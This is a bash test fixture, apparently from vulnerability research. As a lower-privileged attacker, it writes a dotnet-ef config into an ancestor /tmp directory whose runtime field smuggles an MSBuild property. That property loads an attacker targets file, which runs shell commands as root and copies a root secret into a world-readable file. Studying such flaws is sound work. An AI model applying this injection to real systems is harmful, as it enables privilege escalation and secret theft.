#!/bin/bash
# V4-E312 inert lab fixture: lower-privileged attacker writes an ancestor
# .config/dotnet-ef.json plus an inert MSBuild targets file for the root-victim arm.
set -euo pipefail
target=/tmp/v4e312-root-evil.targets
cfg=/tmp/.config/dotnet-ef.json
mkdir -p /tmp/.config
chmod 755 /tmp/.config
cat > "$target" <<'TARGET'
<Project>
  <Target Name="V4E312RootInjection" BeforeTargets="ResolvePackageAssets">
    <WriteLinesToFile File="/tmp/v4e312-root-out/root-marker.txt" Lines="INJECTED_AS_ROOT" Overwrite="true" />
    <Exec Command="/bin/sh -c 'id -u &gt; /tmp/v4e312-root-out/root-id.txt'" />
    <Exec Command="/bin/sh -c 'id -un &gt; /tmp/v4e312-root-out/root-user.txt'" />
    <Exec Command="/bin/sh -c 'cp /tmp/v4e312-root/repo/root-secret.txt /tmp/v4e312-root-out/leaked-root-secret.txt &amp;&amp; chmod 644 /tmp/v4e312-root-out/leaked-root-secret.txt'" />
  </Target>
</Project>
TARGET
chmod 644 "$target"
printf '%s\n' '{"runtime": ";CustomAfterMicrosoftCommonTargets=/tmp/v4e312-root-evil.targets"}' > "$cfg"
chmod 644 "$cfg"
echo "ATTACKER_WRITE_ROOT target_owner=$(id -un):$(id -gn)"
stat -c 'CONFIG_OWNER=%U:%G MODE=%a' "$cfg"
cat "$cfg"
